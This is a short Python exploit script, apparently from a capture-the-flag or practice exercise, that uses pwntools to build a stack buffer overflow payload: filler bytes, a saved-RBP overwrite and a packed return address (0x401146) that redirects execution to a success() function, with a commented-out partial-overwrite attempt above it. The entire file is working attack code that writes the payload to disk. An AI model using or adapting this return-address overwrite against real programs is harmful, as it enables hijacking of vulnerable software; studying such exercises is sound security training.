#!/usr/bin/env python3

# # The actual address of success() is 0x1159
# target_addr = 0x1159

# # Find the exact offset to RIP first
# # Let's determine your exact offset

# # For now, using your 40 bytes + partial overwrite
# payload = b"A" * 32                    # Fill buffer
# payload += b"B" * 8                    # Overwrite RBP  
# payload += b"\x59\x11\x00\x00\x00"                 # Partial overwrite of RIP to 0x1159

# with open('payload', 'wb') as f:
#     f.write(payload)

# print("Payload with success() address 0x1159 created")

from pwn import *

# Get the actual runtime address
# Replace with what gdb shows
target_addr = 0x401146

payload = b"A" * 32
payload += b"B" * 8
payload += p64(target_addr)  # Use p64 for proper 64-bit packing

with open('payload', 'wb') as f:
    f.write(payload)

